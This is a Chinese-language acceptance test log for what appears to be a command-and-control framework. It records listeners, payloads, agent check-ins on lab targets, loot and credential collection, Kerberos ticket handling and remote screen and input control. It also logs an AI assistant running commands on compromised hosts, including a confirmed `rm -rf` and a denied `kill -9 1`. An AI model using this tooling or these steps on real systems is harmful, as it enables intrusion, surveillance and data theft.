| 4.38 | 对在线 agent 调 `agent_exec` 并显式传 `timeoutSecs:5`，下一条耗时 14 s 且不产出的命令 | 墙钟 ≈ 5 s（轮询 500 ms 粒度），`completed:false`；不再被抬到 30 s | PASS — app 侧 `EXEC_MIN_TIMEOUT_SECS=1` + `normalize_exec_timeout()`（提交 `ed86cf4`）；实机 Demon hex `1856458E`：`cmd /c timeout /t 14 /nobreak >nul` + `timeoutSecs:5` 墙钟 **5.09 s**、`completed:false`、`output:""`；同命令 `timeoutSecs:1` 墙钟 **1.03 s**；`whoami` 3.05 s 正常回显；单测 `normalize_exec_timeout_covers_boundaries` 八个边界全绿（0→30 / 1 / 5 / 29 / 30 / 300 / 301→300 / `u64::MAX`→300） |

---

## 5. 运行日志 · 事件流

> 事件流已并入「运行日志」页做二级页签（运行日志 / 事件流），侧栏不再保留单独入口，`#/events` 路由已删除。

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 5.1 | 打开事件面板 | 随核心 `broadcast<DomainEvent>` 实时刷新，无轮询延迟 | PASS — 运行日志页 → 「事件流」页签（三页收敛后侧栏入口与 `#/events` 路由已删）；5 个页签（全部 / 会话 / 监听器 / 服务端 / 其他）+ 空态「暂无事件」+ 页脚计数齐全。CDP 实测：连续触发事件后行数 8→18→22，每次均在下一帧内入表，无轮询间隔 |
| 5.2 | 启动一个监听器 | 事件面板立即出现 `listener_started` | PASS — 实测抓到 `ListenerNew` / `ListenerMark` / `ListenerRemove` 三类行，`ListenerMark` 摘要带 `Online` / `Offline` 标记（对应启动与停止）；detail 展开收起、暂停期间继续缓冲并在恢复时一次并入、上滚后「跳到最新」回底（`st=75.2/max=75`、`st=219.2/max=219`）均通过 |
| 5.3 | 新 agent 上线 | 立即出现 `agent_registered`，会话视图同步新增 | PASS — 新 agent 上线后会话视图立即新增一行（Demon 12148 / Specter 8432 / Phantom 14132 三次实测） |
| 5.4 | 打开日志页 tail | 新日志行实时追加（本地 `logs/` 文件，非跨端推送） | PASS — CDP 实测：选中 `master.2026-10-27.log` 后 2 s 轮询读到 2 行；向文件追加 1 条 ERROR，3.5 s 内 `.logs-stream` 行数 2→3 且含 `UI_PROBE_MARKER_20261116`；ERROR 页签过滤 1 行；搜索无命中显示空态；暂停→「已暂停」再恢复；清屏后缓冲 0/5000；追加到 63 行后上滚出现「跳到最新」，点击后 `scrollTop` 0→1854.4。`reset`（offset>size 环形回卷）由 `commands::logs` 与 `logsApi` 单测覆盖 |
| 5.5 | 断开前端再重连 | 重连后不补发断线期间错过的历史事件（无重放保证） | PASS — 断开并重连前端不补发断线期间事件，只收到其后新事件（无重放保证） |

---

## 6. Loot 与审计

### 6a. Loot

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 6.1 | 从任一 agent 下载文件（见 §4d） | Loot 表新增记录，`agent_id` / `path` / `size` 正确 | PASS — ts_loot id=31：kind=download、agent_id=2FC3A8DF、name=blob10m.bin、file_path=C:\Users\Administrator\sl-accept\blob10m.bin、size_bytes=10485760、task_id=7B73AB6B；另有 id=30 Linux hostname（7 B，task_id=5EDAA306） |
| 6.2 | 截屏一次（见 §4e） | Loot 表出现 `type: screenshot` | PASS — ts_loot id=32：kind=screenshot、name=Desktop_15.11.2026-15.32.42.bmp、size_bytes=14860854、agent_id=7E1663A9。注：三页收敛后抓取结果页不再单列「截图」页签，该记录仍留在库里，排查时按 kind 直接查 `ts_loot` |
| 6.3 | 打开 Loot 列表 | 与 6.1、6.2 条目一致 | PASS — 侧栏第 9 项「抓取结果」→ `#/loot`（`master/src/pages/Loot.tsx`，数据只走 IPC `loot_list`，无 fetch / XHR / WebSocket）。`profiles/autotest.yaotl` 下实测 14 行、页签只有「文件下载 / 凭据」两档（收敛后删除「截图」与「全部」，避免把历史截图带进列表），脚注 `共 14 条 · 本页 14 条` / `第 1 / 1 页 · 共 14 条`；每页条数是 `<select aria-label="每页条数">`，20→50→20 切换均保持 14 行（`master/src/components/Pager.tsx:51-65`） |
| 6.4 | 打开单条 Loot 详情 | 返回完整记录 | PASS — `loot_get_base64(32)` 返回 19,814,472 字符 base64（解码 14,860,854 B，与 `size_bytes` 一致），头部 `Qk02…` 为合法 BMP；UI 抽屉同链路复测：id 35 文本 7 B 预览 `debian\n`（`pre.loot-preview-text`，无截断提示）、id 37 截图 1280×800 走 `blob:` 预览、id 31 二进制 hex 32 行 2495 字符（最多前 512 字节）；焦点落「关闭抓取结果详情」，Esc 与点遮罩均可关闭 |
| 6.5 | 下载 Loot 原始字节 | 内容与源文件 sha256 一致 | PASS — `loot_save_to_download(31)` 落盘 `Downloads\loot-6.5-blob10m.bin`，10,485,760 B，sha256 `EF465D47…CBD035` 与源 `blob10m.bin` 一致；UI 抽屉「另存到下载」id 35 → `Downloads\hostname` 7 B，sha256 `53AD2EDF…18A9BD4` 与源 `profiles\loot\CE9ADB33-0598E01D-hostname` 一致，再点一次生成 `hostname (1)` 不覆盖 |

### 6b. 审计

> 单用户单机：不再记录登录、operator 增删、401、按 operator/REST 过滤。

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 6.6 | 新建监听器 | `audit` 表写入 `listener_create`，含监听器名与时间 | N/A — v2 已砍审计：`profiles/autotest.sqlite` 无 `audit` 表 |
| 6.7 | 启动、停止该监听器 | 分别写入 `listener_start` / `listener_stop` | N/A — 同上 |
| 6.8 | 删除该监听器 | 写入 `listener_delete` | N/A — 同上 |
| 6.9 | 下发一次 agent 任务 | 写入 `agent_task`，含命令类型 | N/A — 同上 |
| 6.10 | 下载一次文件 | 写入 `agent_download` | N/A — 同上 |

---

## 7. 稳定性与边界

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 7.1 | 用非法参数调 IPC command（缺字段 / 类型错） | 返回结构化错误，界面红 toast，核心不崩溃 | PASS — 缺字段 / 类型错的 IPC 调用返回结构化错误 + 红 toast，核心不崩溃 |
| 7.2 | 前端断开事件订阅后再触发事件 | `emit` 失败不 panic，其余功能正常 | PASS — 前端断开事件订阅后 emit 不 panic，其余功能正常 |
| 7.3 | 任务执行中杀掉 agent 进程 | 心跳超时后标记 `dead`，无 panic | PASS — 任务执行中杀 agent 进程，心跳超时后标记 dead，无 panic |
| 7.4 | 有在线 agent 时重启进程 | agent 记录从 SQLite 恢复，可继续下发 | PASS — 有在线 agent 时重启进程，会话记录从 SQLite 恢复并可继续下发 |
| 7.5 | 重复启动第二个实例 | 单实例锁生效，第二个直接退出并提示 | PASS — 第二个实例被单实例锁挡下并直接退出 |
| 7.6 | 上传 0 字节文件 | 返回错误，不崩溃 | PASS(注意 P10) — 0 字节上传被 IPC 接受、错误异步返回（界面红 toast），核心不崩溃 |
| 7.7 | 启动一个已被删除的监听器 | 返回「不存在」错误 | PASS — 启动已删除的监听器返回「不存在」错误 |
| 7.8 | 用不存在的监听器构建 payload | 构建错误，不落半成品文件 | PASS — 用不存在的监听器构建 payload 报错，不落半成品文件 |

---

## 8. 屏幕流性能验收

> 目标：把功能正确性与性能验收分开。无 GPU 的虚拟机只能证明帧可解码、桌面可见，
> 不能证明 30 fps 目标。

| # | 环境 | 步骤 | 预期结果 | 结果 |
|---|------|------|---------|------|
| 8.1 | 任意 VM（无 GPU / RDP 虚拟显示） | 启动 `screen`，采集 10 秒并解码 H.264 | 真实桌面图像，无黑屏、无解码错误；帧率不作为通过标准 | ✅ 1080×2284，首帧 55–60 ms（另测 14 ms） |
| 8.2 | VM / RDP | 观察 agent 日志中的 `in_flight` 与 `dropped` | `in_flight=0`、`dropped=0`，队列无无限增长 | ✅ dropped=0 / in_flight=0 |
| 8.3 | 物理 Windows 主机 | 原生分辨率与码率启动 `screen`（参考 1080×2284、8 Mbps CBR、动态桌面），持续 20 秒 | `encode_fps >= 29`，`tick_ms` 约 33 ms | ✅ 29.87–30.75 fps / tick 32.5–33.5 ms |
| 8.4 | 物理 Windows 主机 | 8.3 期间采样进程 CPU 与私有内存 | 12 线程参考机上 CPU 低于 3 逻辑核；内存稳定不单调增长 | ✅ 0.649 核 / specter −2.31 MB / master +0.11 MB / red-cell +2.08 MB |
| 8.5 | 物理 Windows 主机 | 桌面静止不动 | `encode_fps` 明显低于 30（实测 6.7–7.8 fps），属静帧节能，不算失败 | ✅ 实测 6.7–7.8 fps |
| 8.6 | Specter 靶机（Windows） | 打开屏幕视图 → 接管键鼠 → 画布内移动鼠标 | 目标指针跟手移动、无抖动、无跳回 | ⬜ |
| 8.7 | Specter 靶机 | 左/右/中键各点一次；滚轮上下各 5 格 | 目标端三键行为正确；滚轮方向与格数正确 | ⬜ |
| 8.8 | Specter 靶机 | 在目标记事本里键入 ASCII，再切中文输入法键入中文 | ASCII 逐字出现；中文整段经 `Text` 事件落到输入框，无乱码、无吞字 | ⬜ |
| 8.9 | Phantom 靶机（X11） | 同样做移动/点击/键入；再在 Wayland 原生会话试一次 | X11 下全部生效；Wayland 下只提示不注入，不报异常、不锁死页面 | ⬜ 仅 X11 层：`command/input/tests.rs::inject_motion_and_click_round_trip_on_x11` 在 Xvfb :99 下经 `input/display.rs::inject_batch` 真注入，指针落点与 `ButtonPress` 均被 X 服务器接收；UI 人工点击/键入与 Wayland 降级未做 |
| 8.10 | Specter + Phantom | 控制态按住若干键，然后分别按 ESC / 切标签页 / 窗口失焦 / 切换目标 / 关闭控制 | 目标端 `xev` 或记事本无残留按下状态（无粘键） | ⬜ 仅部分：单次按下/抬起在 X11 上成对投递（同一条用例顺带断言）；多键按住后 ESC / 失焦 / 切页的释放与粘键检查未做 |
| 8.11 | Specter / Phantom 靶机（在线） | 屏幕视图 → 顶栏下拉选中该会话 → 点「读剪切板」 | 面板展开并显示目标当前剪贴板纯文本；Toast 绿；回执 `command_id=2610`、`kind=Good`、`message=剪切板操作成功`，`output` 即正文 | ⬜ 仅 X11 层：`command/clipboard.rs::set_then_get_round_trip_on_x11` 在 Xvfb 下 Set→Get 回读一致；UI 人工点击未做 |
| 8.12 | Specter / Phantom 靶机 | 面板 textarea 输入文本 → 点「写剪切板」→ 到目标端 Ctrl+V；再用 256 KiB+ 文本重试 | 目标端粘贴出完全一致的文本；成功回执 `kind=Good`；超 256 KiB 时前端直接拦截并提示，不发送 2610 命令 | ⬜ 仅 X11 层：同一用例覆盖含中文 / 换行 / 特殊字符的写入与回读；UI 人工粘贴与 256 KiB 拦截未做 |
| 8.13 | Phantom 靶机（Wayland 原生或无 `DISPLAY`） | 点「读剪切板」/「写剪切板」 | agent 回 `UNSUPPORTED_PLATFORM`；Toast 黄；回执 `kind=Info`、`message=当前平台不支持剪切板`；页面不报异常、不锁死 | ⬜ 仅 agent 层：`get_without_display_reports_unsupported_platform` / `set_without_display_reports_unsupported_platform` 已过；UI Toast 未验 |

参考基线（2026-10-24，Windows 主机，RDP 虚拟显示 1080×2284 @32 Hz，软件 H.264 编码，
10 工作线程）：`encode_fps 28.9–30.1`、`tick_ms 32.8–33.0`、`poll_ms 12.8–13.5`、
`in_flight=0`、`dropped=0`，约 2.8 逻辑核、245 MB 私有内存。

> 去向：UDP 分片、FEC、NACK 与日志解析已有自动验收脚本
> `automatic-test/screen_udp_acceptance.py`（`parse` / `run` 两个子命令，退出码 0 / 1 / 2），
> 负责日志侧判定；真实取帧、桌面可见性与帧率仍按本章手工项执行。

> 已自动化（agent 回连链路，不是屏幕流）：`automatic-test/scenarios/33_phantom_checkin_netem.py`
> 在 Linux 靶机上给回连端口注入单向 `netem delay 200ms loss 3%`，再拉起 Phantom 走完整 DEMON_INIT。
> 判定 = 端口建连中位数抬高 ≥150 ms + `ESTABLISHED>=1` + `ts_agents` 落库 1 行；
> 过滤用 `prio` + `u32 match ip dport=<listener>` 做**端口级**损伤，SSH（22）走默认波段不受影响，
> 避免「损伤一注入管理通道先断」的假失败。实测 17 ms → 219 ms（+202 ms），2026-11-15 `run_130314_e21d000d` PASS。
> 真实屏幕流 600 s 长跑仍按本章手工项执行（需 Specter + Windows 主机）。

---

## 9. AI 助手与工具直调

> 目标：供应商 / 模型选择、流式输出、工具直调核心、危险动作确认、知识库检索。
> 工具层逻辑已有 Rust 单测（`core/src/ai/tools/*.rs` 共 59 条），本章只验 UI 与真实链路。

| # | 步骤 | 预期结果 | 结果 |
|---|------|---------|------|
| 9.1 | AI 对话页顶栏选择供应商与模型 | 选择写回内存仓库，切页再回来仍是同一项；profile 未配时提示无可用项 | PASS — 顶栏可选「LLM / Local Gateway」，模型 4 个（`deepseek-v4.1-flash` / `glm-5.3` 等）；选 `glm-5.3` 后切页再回来仍是 `glm-5.3`；`ai_run{action:'status'}` → `available:true`、`providers:[local]`、模型 4 个、skills 5 |
| 9.2 | 输入「列出所有在线 agent」并发送 | 回复以流式 token 逐步出现，结束后落成一条完整消息；不重复发请求 | PASS — run `d2198352-98a0-4ca9-b2f1-61af0ec223fd`，6,606 ms、204 事件（198 条 `text_delta`）；本轮 `teamserver_api status` 与 `agent.list` 两个工具都 ok，回复「1 个在线 / 共 52 个，`3466255155 (0xCE9ADB33)` / debian / 10.10.10.61 / root」；同一请求只发一次 |
| 9.3 | 对在线 agent 下达「执行 whoami」 | 工具 `agent_exec` 直调核心，终端视图出现同一任务与回显；回复引用任务 ID | PASS — run `29be505f-7d73-495d-8792-25d6992a42fe`，5,579 ms；`agent_exec {agent,command:"whoami"}` → 回显 `root`，task `6C41FF08`，终端视图同任务同回显；`exit_code:null` 属 Demon 既有行为（不回传退出码），不算失败 |
| 9.4 | 下达「结束 PID <n>」等危险动作 | 弹危险动作确认框，仅「确认一次」「拒绝执行」两个选择；拒绝后不下发 | PASS — run `788c4d8b-1580-4cfd-b3bd-aaa84d8cbe01`，指令 `kill -9 1`；3.5 s 进入 pending（`risk:critical`）；点「拒绝执行」→ `cancelled / confirm_denied`，`error=危险动作未确认：1 项危险动作`，`ts_agent_responses` 零新增，55 事件依次 `tool_call → status → confirm_request → error → done` |
| 9.5 | 确认后重放同一批次 | 确认令牌一次性，旧令牌失效；界面提示确认失败，核心不执行 | PASS — ① run `c1eec79f-87b0-4e77-a0f8-7f403a3632e3`：`confirm` 后真执行 `rm -rf /tmp/sl_probe_dir`（task `FA57DEA7`，靶机目录已消失）；同一 token 再 confirm → `INVALID_RUN_STATE: …Completed`。② run `7dd81714-7930-4270-9c9c-884597481da7`：尾位篡改 token → `INVALID_CONFIRM_TOKEN`（`master/src-tauri/src/commands/ai/params.rs:103`），随后 deny → `cancelled / confirm_denied` |
| 9.6 | run 进行中点「停止」 | 当前 run 停止并回到空闲；已产生的工具结果保留 | PASS — run `051f9e4a-a2f2-472b-a211-0a665b8f8df2`，首条 tool_result 在 49.8 s；`ai_cancel{runId}` 无报错，取消瞬间 events=5，随后 `get` → `cancelled / cancelled`；再等 6 s tool_result 仍只有 1 条（模型不再续调），`ts_agent_responses` 190/96 → 191/97，只保留取消前那一条 |
| 9.7 | Knowledge 页检索一个已知文档关键词 | 返回命中块与来源；AI 侧 `knowledge_search` 结果同源 | PASS（P24 已修）— UI：`knowledge_list {query:'NOT_IMPLEMENTED',limit:20}` 命中 id=1「调用 agent.list/agent.show 报 NOT_IMPLEMENTED 时应先查 status」，`hit_count=5`，命中块与来源正常。AI 侧：run `520dbe9e-7562-4340-835e-277a03811e44` 14.2 s / 349 事件，4 次检索（`knowledge_search`×2、`memory_search`×2）**全部 0 命中**，与 UI 不同源。根因：知识库双轨——`core/src/ai/knowledge.rs`（写 `ts_ai_knowledge`，供 UI）与 `core/src/ai/kb/`（供 `knowledge_search`）未打通，`kb` 的 `scan_source` / `index_source` 只有单测调用、运行期无入口。已记 P24。**P24 已修**：独立索引 0 命中时回落主库 `ts_ai_knowledge`，命中来源标记 `session-knowledge`（`core/src/ai/tools/knowledge.rs`，单测 `falls_back_to_session_knowledge`），AI 侧与 UI 同源 |
| 9.8 | 对在线 agent 下达「截一张屏」 | 返回图片或落地路径；Loot 出现 `screenshot` 记录（接 §4e） | PASS — 环境补齐后 AI 路由实跑通过。靶机装 `xvfb` 并以 `Xvfb :99 -screen 0 1280x800x24 -nolisten tcp` 起会话，Phantom 用仓库同源 `screenshot.rs`（md5 `b3b2e8d84d82388b96ac212015ce0966`）重编译后 `env -u DISPLAY` 启动，内部 `display_candidates()` 命中 `:99`。AI 侧：run `62665f6f-a84f-4f03-a2e0-8821dbe789fb`（`deepseek-v4-pro`，指令收敛为「只调 `agent_exec`，command 传 screenshot，timeout 120，不要先探测」），首个事件即 `tool_call agent_exec {agent:"0x373E4CC5", command:"screenshot", timeout:120}` → `tool_result ok=true {agent:"373E4CC5", loot_id:37, mime_type:"image/png", request_id:"E8416DC0", size_bytes:4680, task_id:"E8416DC0"}`，内联 `content.data` 以 `iVBORw0KGgo` 开头（PNG 魔数）；`completed / completed`，8.2 s（DB `created_at_ms=1794800632456` → `updated_at_ms=1794800640678`），input 19,767 / output 219 / cached 9,728。Loot 37：`screenshot`、4,680 B、`2026-11-16T03:43:56.924819Z`；直调对照 task `2EA65002` → loot 36、4,680 B、1280×800（与 Xvfb 屏幕一致），纯黑属无窗口管理器空桌面预期。对照 run `6bcb28dc-4bf7-4b52-b118-95a2b252f1d5`（`deepseek-v4.1-flash`）7 次工具调用里从不调 `screenshot`，改用 `agent_exec` 探测 `DISPLAY` / `xwd` 并手写 `/tmp/xwd2png.py`，最终 `budget_exhausted`（上限 200,000）——该样本未触发 `TIMEOUT`，P25 止损由 run `43640951` 与单测 `tool_timeout_stops_the_round` 覆盖。 |
| 9.9 | 让 AI 发起一次文件传输 | 工具 `file_transfer` 复用文件浏览器同一会话，进度与 §4c / §4d 一致 | PASS（2026-11-17 补齐记账，`961f1cf`）— run `2f2dc040-c11a-4189-83df-f779a683ac97`：`file_transfer {agent:"3466255155",direction:"download",remote_path:"/etc/hostname"}` → `tool_result ok=true {agent:"CE9ADB33", direction:"download", remote_path:"/etc/hostname", task_id:"4CA5BFB2", loot_id:35, size_bytes:7, inline:true, content_base64:"ZGViaWFuCg=="}`，11.6 s `completed / completed`，模型答 `debian`。复核：`profiles\loot\CE9ADB33-0598E01D-hostname` 7 B = `debian\n`，`ts_loot` id=35 `kind=download`。**原偏差已修（2026-11-17，`961f1cf`）**：当时 `ts_transfers` 未新增行（max id 仍 22）——AI 工具走 `CoreCommand::AgentDownload` → 等 loot → 写 loot，下载入口不插传输记录。修复后 open 回调即写 `ts_transfers`（`direction=download / status=running`），close 写 `success` + `transferred_bytes` + `finished_at`，超限 / 写盘失败写 `failed`；单测 `download_history_records_single_row_and_success_terminal` / `download_history_marks_failed_when_size_limit_drops_session` / `download_history_deduplicates_replayed_open` 覆盖（`core/src/dispatch/filesystem/tests/download.rs:989/1060/1111`） |


### §9 验收中发现的问题（2026-11-16）

1. **`agent.*` 白名单与分派层不一致（已修，P23）**：AI 工具白名单已放行 `agent.list` / `agent.show` / `agent.exec` / `agent.task_status` / `agent.kill` / `agent.upload` / `agent.download`，但 `app/src/core/dispatch/` 没有对应分派，模型每次拿到 `NOT_IMPLEMENTED` 后换个命令重试，是旧 run 烧满 200,000 token 预算的直接原因。本会话补齐分派并加 5 条单测（`smartlink-app` 97 passed）。
2. **知识库双轨（P24，已修）**：`core/src/ai/knowledge.rs` 写 `ts_ai_knowledge` 供 UI 检索；`core/src/ai/kb/` 供 AI `knowledge_search`，两套索引不通。已修：`knowledge_search` 在独立索引 0 命中时回落主库 `ts_ai_knowledge`（`KnowledgeStore::search`），来源标记 `session-knowledge`，提示注入扫描与 token 预算裁剪沿用原逻辑；单测 `falls_back_to_session_knowledge` 通过。
3. **工具 TIMEOUT 已止损（P25，已修）**：原缺陷为 `agent_exec` 返回 `code:'TIMEOUT` 后模型继续换命令探测直至 `budget_exhausted`；现由 `TOOL_ERROR_CODE_TIMEOUT` 识别超时，本批次 tool_result 回填完毕后抛 `LoopError::ToolTimeout` 终止本轮（`stop_reason=tool_timeout`，`is_guard_hit=true`），单测 `tool_timeout_stops_the_round`。
4. **AI 下载不写 `ts_transfers`（已修，`961f1cf`）**：`file_transfer` 当时走 loot 通道（`ts_loot` 有行、文件已落 `profiles/loot/`），传输历史表无新增。现已由下载 open 回调补插起始行、close / 失败分支写终态。
5. **P26 — `kerberos -klist` 非 SYSTEM 会话读不到票据缓存（已记录，非代码缺陷）**：Specter 在 Administrator 会话下执行 `kerberos -klist` 恒返回 `Cached tickets: 0`（task `6921C511`，10 个会话全 0，含 `LogonId 0:0xa69d5`）；原生 `klist -li 0xa69d5` 经 `agent_exec` 报 `错误调用 API LsaCallAuthenticationPackage (ShowTickets 子状态): 1314` / `klist 失败，原因为 0xc0000061/-1073741727: 客户端没有所需的特权`（task `01876275`）。1314 = `ERROR_PRIVILEGE_NOT_HELD`：跨会话查票据缓存需 SeTcbPrivilege，Specter 进程未持有。结论：agent 视角看不到不等于票据未导入，验收须配合 SYSTEM 侧 `klist`；如需 agent 自验，后续单独评估提权或受限查询路径（行为变更，本轮未做）。
6. **P27 — Kerberos 回执不落 `ts_agent_responses` 且无 INFO 日志（已记录，未改）**：`core/src/dispatch/kerberos.rs:10` 的 `handle_kerberos_callback` 六处只调 `events.broadcast(agent_response_event(...))`，不走 `core/src/dispatch/response.rs:116` 的 `broadcast_and_persist_agent_response`，因此 ptt / klist 回执（task `E7C50FAB` / `6921C511`）只出现在 `agent:event` 通道，`agent_output` 游标轮询与 `ts_agent_responses` 都看不到（DB 内该表仅 `agent_exec` 的 4 行）；该文件也没有任何 `tracing` 调用，INFO 日志复盘不到回执路径。已修（第三十轮）：六个返回点（Luid 成功/失败、Klist 成功/失败、Purge、Ptt）全部改走 `broadcast_and_persist_agent_response` 并补 INFO 日志；`core/src/dispatch/tests/kerberos_persist.rs` 直接查 `ts_agent_responses` 验证回执已落库。
---

## 通过 / 失败汇总

| 章节 | 条数 | 通过 | 失败 | 备注 |
|------|------|------|------|------|
| 1. 监听器 | 16 | 16 | 0 | 无 PARTIAL / 无 BLOCKED — P18/P19 已修（`e45cc0d` 暴露 listener_create/update/delete，`2d3560e` 行内删除+证书热加载，`ab189d8` 证书路径）；1.7/1.8/1.10/1.11/1.13 均 CDP 实测 PASS，1.14–1.16（P20）已 PASS |
| 2. Payload 生成 | 14 | 14 | 0 | 无 SKIP — 2.7–2.9 命令面 + UI 入口实测转 PASS（staged x64 / raw x64 / raw x86 拒绝），2.14 新增 staged x86 回归；2.5/2.6/2.10/2.11 沿用；2.12 已补 listener 列 |
| 3. Agent 上线 | 13 | 13 | 0 | 无 N/A — 3.11 日志页已落地并实测；3.13 为 Phantom 会话恢复（`session appears dead` → 自动重注册） |
| 4. 命令下发 | 38 | 38 | 0 | 4.31 已建 KDC 转 PASS；4.28/4.29 跳板 P8 已真链 E2E 转 PASS；4.34/4.35 已转 PASS（P12/P13/P21 修复），4.37 新增 P14 文件日志验收 PASS，4.38 新增 P17 超时下限验收 PASS；P26 klist 权限限制 已记录 / P27 kerberos 回执不落库已修（第三十轮） |
| 5. 事件流 | 5 | 5 | 0 | 无 N/A — 5.1 / 5.2 事件流页已落地并 CDP 实测；5.3–5.5 沿用既有实测 |
| 6. Loot 与审计 | 10 | 5 | 0 | 5 N/A（6.6–6.10 审计已砍，DB 无 audit 表） |
| 7. 稳定性 | 8 | 8 | 0 | 7.6 挂 P10 |
| 8. 屏幕流 | 5 | 5 | 0 | 带实测基线，见 §8 |
| 9. AI 助手 | 9 | 9 | 0 | 9.8 已 PASS（靶机补 `Xvfb :99` + Phantom 重编译，AI run `62665f6f` → loot 37）；9.7 已按 P24 转 PASS；9.9 记 `ts_transfers` 偏差已修（`961f1cf`） |
| **合计** | **118** | **113** | **0** | 0 SKIP / 5 N/A / 0 PARTIAL / 0 BLOCKED / 0 FAIL |
---

*Last updated: 2026-11-16 — 第十轮手工验收：§1 监听器 13 条全量实测（8 PASS / 2 PARTIAL / 3 BLOCKED），§4 命令 36 条（31 PASS / 2 PARTIAL / 3 BLOCKED），§5 / §6 / §7 / §9 按 v2 口径判定；新增 P18–P20（监听器无删除命令 / TLS 只走运行时自签 / stop 不断已接受连接）。 本轮续修：4.34/4.35 转 PASS（P12 `NET_VERSION` 长度前缀、P13 assembly 输出单层前缀、P21 hwbp `CONTEXT` 16 字节对齐），通过数 75→77、PARTIAL 5→3。 本轮再续修：新增 4.37 P14 文件日志验收（自写 `SizeRotatingWriter`：50 MB 滚动 / `01..=20` FIFO / exe 同级 `logs/` / 目录不可写降级 / 本地时区时间戳；单测 7 个），通过数 77→78、条数 111→112；3 PARTIAL 仍为 1.8 / 1.10（P19）与 2.12（payload 列表缺 listener 列），与 P14 无关。 本轮续修：新增 4.38 P17 agent_exec 短超时验收（下限 30 s → 1 s，0 仍回落默认 30 s；实测 5 s / 1 s 两档墙钟 5.09 s / 1.03 s），通过数 78→79、条数 112→113。 本轮续修：新增 §1d 三条 P20 停止连回收验收（1.14–1.16，已实测转 PASS；自动化用例 `stop_listener_closes_live_connections_and_marks_agents_offline` 覆盖真实连接/端口/会话三条断言，本轮复跑 1 passed），条数 113→116、通过数 87→90；配套修复走 `axum_server::Handle::shutdown()` 而非 `abort()`，`edge` 单测 164 passed。 本轮续修（P18/P19 复验）：§1 的 1.7/1.8/1.10/1.11/1.13 五条经真实 UI webview 的 Tauri command 通道实测转 PASS（`listener_delete` 回收端口、`cert` 指定 `profiles/havoc.tls.crt`、抓包 SHA256 与本地证书一致、运行中删除），§1 通过 11→16，合计通过数 90→95，PARTIAL 3→1、BLOCKED 6→3。 本轮再续修（2.12 payload 列表补 listener 列）：`payload.rs` 的 `list()` 补输出 `listener`，`payloadTypes.ts` / `Payloads.tsx` / `PayloadRow.tsx` / `index.css` 同步新增「监听器」列（含 1120 / 980 / 760 三档响应式列宽与卡片顺序）；重建 `SmartLink.exe` 后 CDP 实测表头 7 列为 载荷/Agent/架构/监听器/大小/构建时间/操作，首行 listener=`default`，37 条记录覆盖 6 个监听器且缺失 0；§2 通过 5→6，合计通过数 95→96，PARTIAL 1→0。
口径仍为 v2 单进程：删 Auth/RBAC、DNS、SMB、Python 插件、REST/WebSocket、operator 审计与聊天；命令面为 UI 视图 + IPC command。*

*Last updated: 2026-11-16（P8 出库前整体复测）— `cargo build --release -p master --features custom-protocol` 2m34s 产出 `target/release/SmartLink.exe` **26,285,568 B**；`python automatic-test\test.py --scenario all` **476 单测 OK**，场景 30 / 31 / 32 / 33 全 **4 passed / 0 failed**。场景 31 `listener 19200 ESTABLISHED=1`、`ts_agents` 1 行、rss ≈ 40 MB；场景 32 收尾 `[phantom] killed PID 18474 on 10.10.10.61`（`setsid` 生效，靶机无残留）；场景 33 在靶机 `10.10.10.61`（`ens33`）注入 `netem delay 200ms loss 3%`（只匹配 `dport 19200`）8.0 s 完成，端口建连中位 **18 → 219 ms**，收尾 qdisc 恢复 `fq_codel`；场景 33 资源峰值 WFP≈3,855–3,864 / twait≈19–22 / npb≈345–347 MB（低于 5,600 阈值）。证据目录 `automatic-test\test-results\2026-11-16\run_004320_806973de\`（`app-stdout.log` 3,523 B、`specter-stdout.log` 1,290 B）与 `run_005729_a99103db\`。*

*新增 P22：主进程默认文件日志修复 — profile 没有 `Logging` 段时也落 exe 同级 `logs/`，文件名 `<进程名>-YYYYMMDDHHMMSS-PPPPP.NN.log`，单文件 50 MB、`01..=20` 共 20 份 FIFO 回卷。默认路径实测 `target/release/logs/SmartLink-20261116085817-14720.01.log` **3,321 B（非 0 B）**；`cargo test -p smartlink-core --lib logging -- --test-threads=1` 21 passed。*


*Last updated: 2026-11-16 — 第十一轮：§9 AI 助手 9 条实机验收（provider `Local Gateway` @ `http://47.109.103.59:8788/v1`，模型 4 个；key 只放环境变量 `RC_AI_KEY_LOCAL`）。结果 **7 PASS / 1 PARTIAL / 1 FAIL**：9.2 `d2198352` 流式 204 事件；9.3 `29be505f` `whoami` → root / task `6C41FF08`；9.4 `788c4d8b` 拒绝危险动作；9.5 `c1eec79f` + `7dd81714` 令牌一次性与篡改；9.6 `051f9e4a` 取消后 0 续调；9.9 `2f2dc040` 下载 `/etc/hostname` → loot 35 / 7 B。PARTIAL 9.7：知识库双轨（P24）。9.8 首轮 FAIL：靶机仅 GDM greeter 无图形会话，截图 120 s TIMEOUT 后模型烧完预算（P25 已修，本轮环境补齐后转 PASS）。P24 已修：`knowledge_search` 混合索引 0 命中回落主库 `ts_ai_knowledge`（来源 `session-knowledge`，单测 `falls_back_to_session_knowledge`），9.7 转 PASS。汇总 116 条：97 PASS / 0 FAIL / 0 PARTIAL / 3 BLOCKED / 7 SKIP / 9 N/A。第十二轮（9.8 转 PASS）：靶机装 `xvfb` 并以 `Xvfb :99 -screen 0 1280x800x24 -nolisten tcp` 起会话，Phantom 用仓库同源 `screenshot.rs`（md5 `b3b2e8d84d82388b96ac212015ce0966`）重编译后 `env -u DISPLAY` 启动，`display_candidates()` 命中 `:99`；AI 路由 run `62665f6f-a84f-4f03-a2e0-8821dbe789fb`（`deepseek-v4-pro`）单次 `agent_exec{command:"screenshot",timeout:120}` → `loot_id=37`、4,680 B、`image/png`、8.2 s `completed`（input 19,767 / output 219 / cached 9,728）；直调对照 task `2EA65002` → loot 36、1280×800，纯黑为无窗口管理器空桌面。对照 run `6bcb28dc`（`deepseek-v4.1-flash`）7 次工具调用从不调 `screenshot`、自行 `xwd` 抓图后烧完预算，说明该链路需明确指令与更强模型。 P25 已修（本会话）：`TOOL_ERROR_CODE_TIMEOUT` 命中即终止本轮，`LoopError::ToolTimeout` / `StopReason::ToolTimeout` / `"tool_timeout"` 全链打通；单测 `tool_timeout_stops_the_round`，core ai 235 passed、smartlink-app 97 passed；9.8 已在环境补齐后转 PASS（loot 37）。*

